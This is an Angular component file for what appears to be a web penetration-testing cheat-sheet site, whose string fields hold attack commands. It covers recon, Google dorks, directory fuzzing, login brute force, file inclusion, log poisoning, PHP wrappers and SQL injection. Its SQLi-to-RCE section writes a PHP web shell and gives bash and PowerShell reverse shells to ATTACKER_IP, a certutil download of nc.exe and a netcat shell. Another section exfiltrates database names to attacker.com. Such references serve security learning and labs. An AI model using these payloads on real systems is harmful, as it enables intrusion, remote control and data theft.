import { Component, DestroyRef, OnInit, inject } from '@angular/core';
import { CommonModule } from '@angular/common';
import { MatExpansionModule } from '@angular/material/expansion';
import { ActivatedRoute, Router } from '@angular/router';
import { takeUntilDestroyed } from '@angular/core/rxjs-interop';
import { Terminal } from '../../shared/terminal/terminal';
import { SectionIndexComponent, SectionIndexItem } from '../../shared/components/section-index/section-index';

@Component({
  selector: 'app-common-services',
  standalone: true,
  imports: [CommonModule, MatExpansionModule, Terminal, SectionIndexComponent],
  templateUrl: './web.html',
  styleUrl: './web.scss',
})
export class Web implements OnInit {

  selectedWebSection: string | null = 'recon';
  readonly sections: SectionIndexItem[] = [
    { id: 'recon', label: 'Recon' },
    { id: 'google-dorks', label: 'Google Dorks', important: true },
    { id: 'technology', label: 'Technology' },
    { id: 'directories', label: 'Directories' },
    { id: 'wordpress', label: 'WordPress' },
    { id: 'authentication', label: 'Authentication' },
    { id: 'sqli', label: 'SQL Injection', important: true },
    { id: 'os-command', label: 'OS Command Injection', important: true },
    { id: 'xss', label: 'XSS' },
    { id: 'file-upload', label: 'File Upload', important: true },
    { id: 'lfi', label: 'LFI / RFI', important: true },
    { id: 'fileInclusions', label: 'File Inclusions' },
    { id: 'ssrf', label: 'SSRF' }
  ];
  private readonly route = inject(ActivatedRoute);
  private readonly router = inject(Router);
  private readonly destroyRef = inject(DestroyRef);

  ngOnInit(): void {
    this.route.queryParamMap
      .pipe(takeUntilDestroyed(this.destroyRef))
      .subscribe(params => {
        const section = params.get('section');
        if (section && this.sections.some(item => item.id === section)) {
          this.selectedWebSection = section;
        }
      });
  }

  selectWebSection(section: string): void {
    this.selectedWebSection = section;
    void this.router.navigate([], {
      relativeTo: this.route,
      queryParams: { section },
      replaceUrl: true
    });
  }

  clearWebSection(): void {
    this.selectedWebSection = 'recon';
  }

  // =========================================================
  // RECON
  // =========================================================

  webRecon = `
nmap -p- --min-rate 5000 <IP>
nmap -p80,443 -sC -sV <IP>

curl -I http://<IP>
curl -I https://<IP>
  `;

  // =========================================================
// GOOGLE DORKS
// =========================================================

googleDorksConcept = `
# Google Dorking

Google Dorking uses advanced search operators to discover
publicly indexed information about a target.

# Common objectives:
- Passive reconnaissance
- Subdomain discovery
- Technology identification
- Endpoint discovery
- Public document discovery
- Attack surface mapping
- Information exposure assessment

# Search engines only return indexed resources.
# Missing results do not prove that a resource does not exist.
`;

googleDorksOperators = `
# Restrict results to a domain
site:example.com

# Search inside URLs
inurl:login

# Search inside page titles
intitle:"Login"

# Search inside page content
intext:"Welcome"

# Search for specific file types
filetype:pdf
ext:pdf

# Exact match
"exact phrase"

# Exclude a term
-word

# Exclude a domain
-site:example.com

# Logical OR
login OR register

# Wildcard
"Welcome to *"

# Date filtering
after:2025-01-01
before:2026-01-01

# Multiple operators
site:example.com inurl:login intitle:"Login"
`;

googleDorksSubdomains = `
# Discover indexed subdomains
site:example.com

# Exclude the main website
site:example.com -site:www.example.com

# Discover development environments
site:example.com inurl:dev

# Discover staging environments
site:example.com inurl:staging

# Discover testing environments
site:example.com inurl:test

# Discover documentation
site:example.com inurl:docs

# Discover support portals
site:example.com inurl:support

# Discover API-related pages
site:example.com inurl:api

# Combine multiple environments
site:example.com (inurl:dev OR inurl:staging OR inurl:test)
`;

googleDorksEndpoints = `
# Login pages
site:example.com inurl:login

# Registration pages
site:example.com inurl:register

# Password recovery
site:example.com inurl:reset
site:example.com inurl:forgot

# Authentication endpoints
site:example.com inurl:auth
site:example.com inurl:sso
site:example.com inurl:oauth

# API endpoints
site:example.com inurl:api
site:example.com inurl:/v1/
site:example.com inurl:/v2/

# API documentation
site:example.com "Swagger UI"
site:example.com "OpenAPI"

# Upload functionality
site:example.com inurl:upload

# Search functionality
site:example.com inurl:search

# Download functionality
site:example.com inurl:download
`;

googleDorksFiles = `
# PDF documents
site:example.com filetype:pdf

# Word documents
site:example.com filetype:doc
site:example.com filetype:docx

# Excel documents
site:example.com filetype:xls
site:example.com filetype:xlsx

# PowerPoint documents
site:example.com filetype:ppt
site:example.com filetype:pptx

# Text files
site:example.com filetype:txt

# Public structured data
site:example.com filetype:csv
site:example.com filetype:json
site:example.com filetype:xml

# JavaScript resources
site:example.com filetype:js

# Multiple file types
site:example.com (filetype:pdf OR filetype:docx)

# Public technical documentation
site:example.com filetype:pdf "documentation"
`;

googleDorksTechnology = `
# WordPress
site:example.com inurl:wp-content
site:example.com inurl:wp-login.php

# Drupal
site:example.com "Powered by Drupal"

# Joomla
site:example.com "Powered by Joomla"

# PHP applications
site:example.com inurl:.php

# ASP.NET applications
site:example.com inurl:.aspx

# Java applications
site:example.com inurl:.jsp

# Atlassian products
site:example.com "Atlassian"
site:example.com "Confluence"

# GitHub
site:github.com "example.com"

# Public developer documentation
site:example.com "developer documentation"
`;

googleDorksParameters = `
# Search for indexed URLs containing parameters
site:example.com inurl:"?id="
site:example.com inurl:"?page="
site:example.com inurl:"?file="
site:example.com inurl:"?search="
site:example.com inurl:"?query="
site:example.com inurl:"?url="
site:example.com inurl:"?redirect="
site:example.com inurl:"?lang="
site:example.com inurl:"?category="
site:example.com inurl:"?product="

# Search engines may ignore punctuation.
# Verify the actual URL before drawing conclusions.

# Parameters are candidates for further assessment,
# not evidence of vulnerabilities.
`;

googleDorksExposure = `
# Information Exposure Assessment

# Search your authorized domain for unexpected indexing
site:example.com intitle:"Index of"

# Search for publicly indexed error pages
site:example.com "Internal Server Error"
site:example.com "Stack Trace"
site:example.com "Application Error"

# Search for test content
site:example.com "Test Page"
site:example.com "Under Construction"

# Search for default server pages
site:example.com "Welcome to nginx"
site:example.com "Apache2 Default Page"
site:example.com "IIS Windows Server"

# Review unexpected documents and directories.
# Record exposure without collecting sensitive data.
# Report unintended indexing to the asset owner.
`;

googleDorksOsint = `
# Public organization information
"Example Company"

# Public technical information
"Example Company" "infrastructure"
"Example Company" "technology"

# Public repositories
site:github.com "Example Company"
site:gitlab.com "Example Company"

# Public security documentation
site:example.com "security policy"
site:example.com "responsible disclosure"
site:example.com "bug bounty"

# Public technical discussions
site:stackoverflow.com "example.com"

# Public job descriptions
site:linkedin.com/jobs "Example Company"

# Job descriptions may reveal technologies,
# frameworks and infrastructure used by an organization.
`;

googleDorksWorkflow = `
# Google Dorking - Reconnaissance Workflow

# 1. Define the authorized scope
site:example.com

# 2. Discover indexed subdomains
site:example.com -site:www.example.com

# 3. Identify technologies
site:example.com inurl:wp-content
site:example.com inurl:.aspx

# 4. Discover application endpoints
site:example.com inurl:login
site:example.com inurl:api

# 5. Discover indexed parameters
site:example.com inurl:"?id="

# 6. Review public documents
site:example.com filetype:pdf

# 7. Assess unexpected indexing
site:example.com intitle:"Index of"

# 8. Record discovered assets and URLs

# 9. Validate findings against the authorized scope

# 10. Continue with active reconnaissance if permitted
`;

googleDorksResources = `
# Google Advanced Search
https://www.google.com/advanced_search

# Google Hacking Database (GHDB)
https://www.exploit-db.com/google-hacking-database

# Google Search Central
https://developers.google.com/search

# Alternative search engines
https://www.bing.com
https://duckduckgo.com
https://search.yahoo.com

# Different search engines may index different resources.
`;

googleDorksNotes = `
# Important Notes

- Google Dorking is primarily passive reconnaissance.
- Search results may be outdated or incomplete.
- Search operators can behave differently over time.
- Indexed content does not imply authorization.
- A search result is not proof of a vulnerability.
- Always verify that discovered assets are in scope.
- Avoid accessing or collecting sensitive information.
- robots.txt is not an access control mechanism.
- Sensitive resources require proper authentication.
- Combine findings with other reconnaissance techniques.
`;

googleDorksPractical = `
# Practical Google Dorks
# Replace example.com with your authorized target.

# Password references in PHP pages
site:example.com filetype:php intext:"password"

# Directory listing
site:example.com intitle:"Index of"

# Administrative panels
site:example.com inurl:admin
site:example.com intitle:"Admin Panel"

# Authentication portals
site:example.com inurl:login
site:example.com inurl:dashboard

# Development and testing environments
site:example.com inurl:dev
site:example.com inurl:staging
site:example.com inurl:test

# PHP error messages
site:example.com "PHP Warning"
site:example.com "Fatal error"

# SQL error messages
site:example.com "SQL syntax"
site:example.com "mysql_fetch"

# Debug information
site:example.com "Stack Trace"
site:example.com "Debug Mode"

# API documentation
site:example.com "Swagger UI"
site:example.com "OpenAPI"

# Public configuration documentation
site:example.com "configuration" filetype:pdf

# Default installation pages
site:example.com "Welcome to nginx"
site:example.com "Apache2 Default Page"

# Publicly indexed URL parameters
site:example.com inurl:"?id="
site:example.com inurl:"?file="
site:example.com inurl:"?redirect="

# Public JavaScript resources
site:example.com filetype:js

# Public technical documents
site:example.com filetype:pdf "infrastructure"
site:example.com filetype:pdf "architecture"

# Notes:
# Search results are potential findings, not confirmed vulnerabilities.
# Only assess authorized assets.
# Avoid collecting or downloading exposed sensitive data.
`;

  // =========================================================
  // TECHNOLOGY
  // =========================================================

  webTechnology = `
whatweb http://<IP>
wappalyzer
nikto -h http://<IP>

curl -I http://<IP>
  `;

  webHeaders = `
curl -I http://<IP>
curl -s http://<IP> | head
  `;

  // =========================================================
  // DIRECTORIES
  // =========================================================

  gobuster = `
# Directory brute force
gobuster dir -u http://<IP>/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50

# Basic fuzzing
gobuster dir -u http://<IP>/ -w <WORDLIST> -t 50

# Search for common web extensions
gobuster dir -u http://<IP>/ -w <WORDLIST> -x php,txt,html,js,json -t 50

# Linux / Apache / PHP extensions
gobuster dir -u http://<IP>/ -w <WORDLIST> -x php,phtml,phps,php3,php4,php5,inc,txt,html,conf,ini,log -t 50

# Windows / IIS extensions
gobuster dir -u http://<IP>/ -w <WORDLIST> -x asp,aspx,ashx,asmx,config,txt -t 50

# Search for backup files
gobuster dir -u http://<IP>/ -w <WORDLIST> -x bak,old,save,tmp,backup,orig,swp -t 50

# Search for compressed files
gobuster dir -u http://<IP>/ -w <WORDLIST> -x zip,tar,gz,tgz,bz2,7z,rar -t 50

# Search for database files
gobuster dir -u http://<IP>/ -w <WORDLIST> -x sql,db,db3,sqlite,sqlite3,dump -t 50

# Search for config and secret files
gobuster dir -u http://<IP>/ -w <WORDLIST> -x env,yaml,yml,json,xml,cfg,cnf,pem,key -t 50

# Search for Git and SVN repositories
gobuster dir -u http://<IP>/ -w <WORDLIST> -x git,svn -t 50

# Filtering (status codes)
gobuster dir -u http://<IP>/ -w <WORDLIST> -s 200,204,301,302,307,403 -t 50

# Exclude responses by length
gobuster dir -u http://<IP>/ -w <WORDLIST> --exclude-length 1234

# Hide negative status codes
gobuster dir -u http://<IP>/ -w <WORDLIST> -b 404,400

# Recursive fuzzing
gobuster dir -u http://<IP>/ -w <WORDLIST> -r

# Fuzzing parameters (GET)
gobuster dir -u "http://<IP>/<SUBDIRECTORY>/?FUZZ=1" -w <WORDLIST>

# Fuzzing auth pages (POST)
gobuster dir -u http://<IP>/<SUBDIRECTORY>/ -w <WORDLIST> -m POST --data 'uname=Dummy&passwd=FUZZ&submit=Submit' -H 'Content-Type: application/x-www-form-urlencoded' -t 50

# Subdomain enumeration
gobuster dns -d mydomain.com -w <WORDLIST>

# Virtual hosting
gobuster vhost -u http://mydomain.com -w <WORDLIST> -H 'Host: FUZZ.mydomain.com'

# Virtual hosting with IP
gobuster vhost -u http://<IP> -w <WORDLIST> -H 'Host: FUZZ.thm'

# Useful wordlists
/usr/share/seclists/Discovery/Web-Content/
/usr/share/seclists/Discovery/DNS/
/usr/share/wordlists/dirbuster/
/usr/share/seclists/Discovery/Web-Content/common.txt
/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
/usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt
`;

feroxbusterCommands = `# Full scan
feroxbuster -u http://<IP>/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 100 -d 1

# Basic directory fuzzing
feroxbuster -u http://<IP>/FUZZ -w <WORDLIST> -t 50

# Common web extensions
feroxbuster -u http://<IP>/FUZZ -w <WORDLIST> -e php,txt,html,js,json -t 50

# Linux / Apache / PHP extensions
feroxbuster -u http://<IP>/FUZZ -w <WORDLIST> -e php,phtml,phps,php3,php4,php5,inc,txt,html,conf,ini,log -t 50

# Windows / IIS extensions
feroxbuster -u http://<IP>/FUZZ -w <WORDLIST> -e asp,aspx,ashx,asmx,config,txt -t 50

# Backup files
feroxbuster -u http://<IP>/FUZZ -w <WORDLIST> -e bak,old,save,tmp,backup,orig,swp -t 50

# Compressed files
feroxbuster -u http://<IP>/FUZZ -w <WORDLIST> -e zip,tar,gz,tgz,bz2,7z,rar -t 50

# Database files
feroxbuster -u http://<IP>/FUZZ -w <WORDLIST> -e sql,db,db3,sqlite,sqlite3,dump -t 50

# Config / secret files
feroxbuster -u http://<IP>/FUZZ -w <WORDLIST> -e env,yaml,yml,json,xml,cfg,cnf,pem,key -t 50

# Recursive scanning
feroxbuster -u http://<IP>/ -w <WORDLIST> -r

# Recursive scan with depth limit
feroxbuster -u http://<IP>/ -w <WORDLIST> -d 2

# HTTPS with self-signed certificate
feroxbuster -u https://<IP>/ -k -w <WORDLIST>

# Filter status codes
feroxbuster -u http://<IP>/FUZZ -w <WORDLIST> --filter-status 404,400

# Filter response size
feroxbuster -u http://<IP>/FUZZ -w <WORDLIST> --filter-size 1234

# Filter words / lines
feroxbuster -u http://<IP>/FUZZ -w <WORDLIST> --filter-words 10 --filter-lines 5

# Extract links
feroxbuster -u http://<IP>/ -w <WORDLIST> -x js,php,html

# Save output
feroxbuster -u http://<IP>/ -w <WORDLIST> -o feroxbuster.txt

# JSON output
feroxbuster -u http://<IP>/ -w <WORDLIST> --json -o ferox.json

# Cookies
feroxbuster -u http://<IP>/ -w <WORDLIST> -C 'PHPSESSID=VALUE'

# Custom headers
feroxbuster -u http://<IP>/ -w <WORDLIST> -H 'Authorization: Bearer TOKEN'

# Custom User-Agent
feroxbuster -u http://<IP>/ -w <WORDLIST> -A 'Mozilla/5.0'

# GET parameter fuzzing
feroxbuster -u 'http://<IP>/<SUBDIRECTORY>/?FUZZ=1' -w <WORDLIST> --filter-size 39

# POST parameter fuzzing
feroxbuster -u http://<IP>/<SUBDIRECTORY>/ -X POST -d 'uname=Dummy&passwd=FUZZ&submit=Submit' -H 'Content-Type: application/x-www-form-urlencoded' --filter-size 1435

# Subdomain enumeration
feroxbuster -u http://FUZZ.mydomain.com -w <WORDLIST> --filter-size 0

# Virtual hosting
feroxbuster -u http://mydomain.com -w <WORDLIST> -H 'Host: FUZZ.mydomain.com' --filter-size 0

# Virtual hosting with IP
feroxbuster -u http://<IP> -w <WORDLIST> -H 'Host: FUZZ.thm'

# Useful wordlists
# /usr/share/seclists/Discovery/Web-Content/
# /usr/share/seclists/Discovery/Web-Content/common.txt
# /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
# /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt
# /usr/share/seclists/Discovery/Web-Content/big.txt
# /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

# Useful targets
# .git/ .git/config .git/HEAD .svn/ .hg/ .htaccess .htpasswd backup/ backups/ dev/ test/ admin/ private/ db/ database/ config/ uploads/ api/ old/ tmp/`;

ffufCommands = `# Basic fuzzing
ffuf -c -u http://<IP>/FUZZ -w <WORDLIST> -t 50

# Common web extensions
ffuf -c -u http://<IP>/FUZZ -w <WORDLIST> -e .php,.txt,.html,.js,.json

# Backup files
ffuf -c -u http://<IP>/FUZZ -w <WORDLIST> -e .bak,.old,.save,.swp,.tmp,.backup,.orig

# Database files
ffuf -c -u http://<IP>/FUZZ -w <WORDLIST> -e .sql,.db,.db3,.sqlite,.sqlite3,.dump

# Config / secret files
ffuf -c -u http://<IP>/FUZZ -w <WORDLIST> -e .env,.conf,.cfg,.ini,.json,.xml,.yaml,.yml,.pem,.key

# Windows / IIS files
ffuf -c -u http://<IP>/FUZZ -w <WORDLIST> -e .asp,.aspx,.config,.ashx,.asmx,.txt

# Filter status codes
ffuf -c -u http://<IP>/FUZZ -w <WORDLIST> -fc 404,400

# Filter response size
ffuf -c -u http://<IP>/FUZZ -w <WORDLIST> -fs 0

# Filter words / lines
ffuf -c -u http://<IP>/FUZZ -w <WORDLIST> -fw 39 -fl 10

# GET parameter fuzzing
ffuf -u 'http://<IP>/<SUBDIRECTORY>/?FUZZ=1' -c -w <WORDLIST> -fs 39

# Multiple parameters
ffuf -u 'http://<IP>/page.php?FUZZ1=test&FUZZ2=test' -c -w <WORDLIST>

# POST parameter fuzzing
ffuf -u http://<IP>/<SUBDIRECTORY>/ -c -w <WORDLIST> -X POST -d 'uname=Dummy&passwd=FUZZ&submit=Submit' -H 'Content-Type: application/x-www-form-urlencoded' -fs 1435

# Login brute force
ffuf -u http://<IP>/login -X POST -d 'username=FUZZ&password=FUZZ2' -w users.txt:FUZZ,pass.txt:FUZZ2 -c -fs 1234

# Subdomain enumeration
ffuf -u http://FUZZ.mydomain.com -c -w <WORDLIST> -fs 0

# Virtual hosting
ffuf -u http://mydomain.com -c -w <WORDLIST> -H 'Host: FUZZ.mydomain.com' -fs 0

# Virtual hosting with IP
ffuf -u http://<IP> -H 'Host: FUZZ.thm' -w <WORDLIST> -fs 0

# Recursive fuzzing
ffuf -c -u http://<IP>/FUZZ -w <WORDLIST> -recursion

# Extensions + recursion
ffuf -c -u http://<IP>/FUZZ -w <WORDLIST> -e .php,.txt,.html,.bak,.old -recursion

# Useful wordlists
# /usr/share/seclists/Discovery/Web-Content/
# /usr/share/seclists/Discovery/Web-Content/common.txt
# /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
# /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt
# /usr/share/seclists/Discovery/DNS/
# /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

# Useful targets
# .git/ .git/config .git/HEAD .svn/ .hg/ backup/ backups/ dev/ test/ admin/ private/ db/ database/ config/ uploads/ api/ old/ tmp/ logs/ .env web.config`;

wfuzzCommands = `# Basic directory / file fuzzing
wfuzz -c -w <WORDLIST> http://<IP>/FUZZ

# File extension fuzzing
wfuzz -c -w <WORDLIST> -z list,php-txt-html-js-json-bak-old http://<IP>/FUZZ.FUZ2Z

# Hide 403 responses
wfuzz -c -w <WORDLIST> --hc 403 http://<IP>/FUZZ

# Hide multiple status codes
wfuzz -c -w <WORDLIST> --hc 403,404 http://<IP>/FUZZ

# Show only valid responses
wfuzz -c -w <WORDLIST> --sc 200,301,302,307,403 http://<IP>/FUZZ

# Filter by response size
wfuzz -c -w <WORDLIST> --hh 0 http://<IP>/FUZZ

# GET parameter fuzzing
wfuzz -c -w <WORDLIST> http://<IP>/<SUBDIRECTORY>/?FUZZ=1

# Multiple parameters
wfuzz -c -w users.txt -w pass.txt http://<IP>/login?user=FUZZ&pass=FUZ2Z

# POST parameter fuzzing
wfuzz -c -w <WORDLIST> -X POST -d 'uname=admin&passwd=FUZZ&submit=Submit' --hc 403 http://<IP>/<SUBDIRECTORY>/

# Login brute force
wfuzz -c -w users.txt -w passwords.txt -X POST -d 'username=FUZZ&password=FUZ2Z' --hc 401,403 http://<IP>/login

# Subdomain enumeration
wfuzz -c -w <WORDLIST> --hc 0 http://FUZZ.mydomain.com

# Virtual hosting
wfuzz -c -w <WORDLIST> -H 'Host: FUZZ.mydomain.com' --hc 0 http://mydomain.com

# Virtual hosting with IP
wfuzz -c -w <WORDLIST> -H 'Host: FUZZ.thm' http://<IP>

# Header fuzzing
wfuzz -c -w <WORDLIST> -H 'User-Agent: FUZZ' http://<IP>/

# Cookie fuzzing
wfuzz -c -w <WORDLIST> -b 'session=FUZZ' http://<IP>/

# Useful wordlists
# /usr/share/seclists/Discovery/Web-Content/
# /usr/share/seclists/Discovery/Web-Content/common.txt
# /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
# /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt
# /usr/share/seclists/Discovery/DNS/

# Useful targets
# .git/ .git/config .git/HEAD .svn/ backup/ backups/ admin/ test/ dev/ private/ db/ config/ uploads/ api/ .env web.config`;
  

lfiInclusions = `
# Local File Inclusion (LFI)
# Vulnerable parameters may include:
# page=, file=, path=, doc=, include=, lang=, template=

# Basic LFI test
http://<IP>/index.php?page=../../../../etc/passwd

# Windows
http://<IP>/index.php?page=../../../../boot.ini

# Deep traversal
http://<IP>/index.php?page=../../../../../../../../etc/passwd

# Windows hosts file
http://<IP>/index.php?page=../../../../../../../../Windows/System32/drivers/etc/hosts

# Common useful files
/etc/passwd
/etc/shadow
/home/<user>/.ssh/id_rsa
/var/www/html/config.php
/var/log/apache2/access.log

# Windows
C:\\Windows\\System32\\drivers\\etc\\hosts
C:\\inetpub\\wwwroot\\web.config

# Typical vulnerable code
include($_GET['page']);
`;

logPoisoning = `
# Log Poisoning

# Common Linux logs
/var/log/apache2/access.log
/var/log/apache2/error.log
/var/log/httpd/access_log
/var/log/nginx/access.log

# Common Windows logs
C:\\xampp\\apache\\logs\\access.log
C:\\xampp\\apache\\logs\\error.log
C:\\inetpub\\logs\\LogFiles\\W3SVC1\\

# Step 1 - Inject PHP into the User-Agent
curl -A "<PHP_PAYLOAD>" http://<IP>/

# Step 2 - Include the poisoned log
http://<IP>/index.php?page=../../../../../../../../../var/log/apache2/access.log&cmd=id

# Step 3 - URL encode spaces if required
http://<IP>/index.php?page=../../../../../../../../../var/log/apache2/access.log&cmd=ls%20-la

# Windows
http://<IP>/index.php?page=../../../../../../../../xampp/apache/logs/access.log&cmd=dir
`;

phpWrappers = `
# PHP Wrappers

# php://filter - Read source code
http://<IP>/index.php?page=php://filter/convert.base64-encode/resource=index.php

# Decode Base64
echo BASE64_OUTPUT | base64 -d

# data://
http://<IP>/index.php?page=data://text/plain,<PHP_PAYLOAD>

# Execute commands
http://<IP>/index.php?page=data://text/plain,<?php system('id'); ?>

# data:// Base64
http://<IP>/index.php?page=data://text/plain;base64,<BASE64_PAYLOAD>

# php://input
curl -X POST -d "<?php system('ls'); ?>" "http://<IP>/index.php?page=php://input"

# expect:// (if enabled)
http://<IP>/index.php?page=expect://id
`;



rfi = `
# Remote File Inclusion (RFI)

# Requires allow_url_include=On

# Start HTTP server
python3 -m http.server 80

# Host the remote PHP file
http://<ATTACKER-IP>/shell.php

# Include remote file
http://<IP>/index.php?page=http://<ATTACKER-IP>/shell.php

# Example with parameter
http://<IP>/index.php?page=http://<ATTACKER-IP>/shell.php&cmd=id

# Reverse shell
<PHP_REVERSHELL>
`;

sqliConcepts = `
# SQL Injection - Basic Concepts

# Description
SQL Injection (SQLi) allows an attacker to manipulate SQL queries
through unsanitized user input.

# Example SQL query
SELECT * FROM users WHERE user_name='leon';

# Vulnerable PHP backend
$sql_query = "SELECT * FROM users WHERE user_name= '$uname' AND password='$passwd'";

# Core Mental Model
# 1. User input is concatenated into SQL query
# 2. Query structure becomes attacker-controlled
# 3. Goal is to change logic, extract data, or execute system actions
`;


sqliTypes = `
# SQL Injection - Types

# Error-based SQLi
' OR 1=1 --

# Union-based SQLi
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--

' UNION SELECT null, database(), user(), @@version --

' UNION SELECT null, table_name, column_name
FROM information_schema.columns
WHERE table_schema=database() --

# Blind SQL Injection

# Boolean-based
' AND 1=1 --
' AND 1=2 --

' AND IF(SUBSTRING(user(),1,1)='a',1,0) --

# Time-based
' AND IF(1=1, SLEEP(5), 0) --

# Stacked Queries
'; DROP TABLE users; --

# Requires support for multiple statements
`;


sqliTesting = `
# SQL Injection - Initial Testing

# Authentication bypass
' OR 1=1 --
" OR 1=1 --
') OR 1=1 --

# Alternative comparisons
' OR '1'='1
" OR "1"="1

# Delay testing
' OR SLEEP(5) --
' AND SLEEP(5) --

# Comment styles
--
#
/* */
`;


sqliFilterBypass = `
# SQL Injection - Filter Bypass

# Common bypass variations
' OR 1=1 -- -
' OR 1=1#
' OR '1'='1'--

# Whitespace bypass
'/**/OR/**/1=1--

# Encoding
%27 OR 1=1 --

# Case manipulation
' oR 1=1 --

# MySQL inline comments
'/*!OR*/1=1--
`;


sqliUnion = `
# SQL Injection - UNION Based

# Requirements
# - Same number of columns
# - Compatible data types

# Find number of columns
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--

# Basic UNION payload
' UNION SELECT null,null,null --

# System enumeration
' UNION SELECT null, database(), user(), @@version --

# Schema enumeration
' UNION SELECT null, table_name, column_name
FROM information_schema.columns
WHERE table_schema=database() --
`;


sqliBlind = `
# SQL Injection - Blind

# Boolean-based extraction
' AND SUBSTRING(user(),1,1)='a' --

# Character-by-character extraction
' AND ASCII(SUBSTRING(user(),1,1))=97 --

# Time-based extraction
' AND IF(ASCII(SUBSTRING(user(),1,1))=97, SLEEP(5), 0) --

# Boolean logic
' AND 1=1 --
' AND 1=2 --

# Time delay
' AND SLEEP(5) --
`;


sqliEnumeration = `
# SQL Injection - Enumeration

# Current database
database()

# Current database user
user()

# Database version
@@version

# Current user
current_user()

# Version
version()

# Information schema
information_schema.tables
information_schema.columns

# Example
' UNION SELECT null, database(), user(), @@version --
`;


sqliRce = `
# SQL Injection → RCE

# Core attack chain
SQLi
→ DB Enumeration
→ File Read / File Write / Command Execution
→ Web Shell
→ Reverse Shell
→ System Access


# ==========================================
# LINUX - MYSQL / MARIADB
# ==========================================

# Read local files
SELECT LOAD_FILE('/etc/passwd');

# Useful targets
/etc/passwd
/etc/shadow
/var/www/html/config.php
/home/user/.ssh/id_rsa

# Write PHP web shell
SELECT '<?php system($_GET["cmd"]); ?>'
INTO OUTFILE '/var/www/html/shell.php';

# Trigger commands
http://TARGET/shell.php?cmd=id
http://TARGET/shell.php?cmd=whoami

# Listener
nc -lvnp 4444

# Trigger reverse shell
http://TARGET/shell.php?cmd=bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'


# ==========================================
# POSTGRESQL
# ==========================================

# Command execution
COPY (SELECT '') TO PROGRAM 'id';

# Reverse shell
COPY (SELECT '') TO PROGRAM
'bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"';


# ==========================================
# WINDOWS - MSSQL
# ==========================================

# Command execution
EXEC xp_cmdshell 'whoami';

EXEC xp_cmdshell 'ipconfig';

EXEC xp_cmdshell 'net user';

# Enable xp_cmdshell if required
EXEC sp_configure 'show advanced options',1;
RECONFIGURE;

EXEC sp_configure 'xp_cmdshell',1;
RECONFIGURE;


# ==========================================
# POWERSHELL
# ==========================================

# Listener
nc -lvnp 4444

# PowerShell reverse shell
EXEC xp_cmdshell 'powershell -NoP -NonI -W Hidden -Exec Bypass -Command
$client = New-Object System.Net.Sockets.TCPClient("ATTACKER_IP",4444);
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes,0,$bytes.Length)) -ne 0){
$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);
$sendback = (iex $data 2>&1 | Out-String );
$sendback2 = $sendback + "PS " + (pwd).Path + "> ";
$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
$stream.Write($sendbyte,0,$sendbyte.Length);
$stream.Flush()
}';


# ==========================================
# FILE DOWNLOAD
# ==========================================

# Download payload using certutil
EXEC xp_cmdshell 'certutil -urlcache -split -f
http://ATTACKER_IP/nc.exe C:\Windows\Temp\nc.exe';


# Spawn netcat shell
EXEC xp_cmdshell 'C:\Windows\Temp\nc.exe ATTACKER_IP 4444 -e cmd.exe';


# ==========================================
# ATTACK CHAIN
# ==========================================

SQLi
→ File Read
→ File Write
→ Web Shell
→ Command Execution
→ Reverse Shell
→ Privilege Escalation
`;


sqliOob = `
# Out-of-Band (OOB) SQL Injection

# Used when no direct output is visible.

# MySQL file/DNS-style request
SELECT LOAD_FILE(CONCAT('\\\\attacker.com\\', database()));

# OOB techniques can use:
# - DNS exfiltration
# - HTTP requests
# - External callbacks
`;


sqliFlow = `
# SQL Injection - Practical Exploitation Flow

# 1. Detect injection point
'
"
boolean change

# 2. Identify SQLi type
Error-based
Union-based
Blind
Time-based
Stacked

# 3. Determine number of columns
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--

# 4. Extract DB information
database()
user()
@@version()

# 5. Enumerate schema
information_schema.tables
information_schema.columns

# 6. Enumerate users / privileges

# 7. Test file read / file write

# 8. Test command execution

# 9. Obtain shell if possible

# 10. Continue with privilege escalation
`;


sqliNotes = `
# SQL Injection - Important Notes

# Always confirm the injection type before testing large payloads.

# Blind SQLi is common in modern applications.

# WAF bypass requires adapting the payload to the filter.

# Identify the DBMS before using DB-specific syntax.

# Common DBMS
MySQL / MariaDB
MSSQL
PostgreSQL

# RCE depends heavily on database privileges.

# MySQL FILE privilege can be critical.

# xp_cmdshell may be disabled in MSSQL.

# SQLi does not automatically mean RCE.

# Typical attack chain
SQLi
→ Enumeration
→ Data Extraction
→ File Read / Write
→ Command Execution
→ Shell
→ Privilege Escalation
`;

fileInclusionWorkflow = `
# File Inclusion Workflow

# 1. Identify potentially vulnerable parameters
page=
file=
path=
include=
template=
lang=

# 2. Confirm LFI
../../../../etc/passwd

# 3. Try Windows files
../../../../boot.ini
../../../../Windows/System32/drivers/etc/hosts

# 4. Attempt source disclosure
php://filter/convert.base64-encode/resource=index.php

# 5. Look for useful files
/etc/passwd
/etc/shadow
/var/log/apache2/access.log
/var/www/html/config.php

# 6. Test log poisoning

# 7. Test PHP wrappers

# 8. If remote inclusion is possible, test RFI

# 9. Escalate to code execution where applicable
`;

directoryTraversal = `
# Basic directory traversal
http://<IP>/index.php?page=../../../../etc/passwd
http://<IP>/index.php?page=../../../../../../Windows/System32/drivers/etc/hosts
http://<IP>/index.php?page=../../../../home/<user>/.ssh/id_rsa
`;

directoryTraversalParameters = `
# Potentially vulnerable parameters
page=, file=, path=, doc=, folder=, include=, lang=, template=

# Establish the expected value and test traversal
http://<IP>/index.php?page=about.html
http://<IP>/index.php?page=../../../../etc/passwd
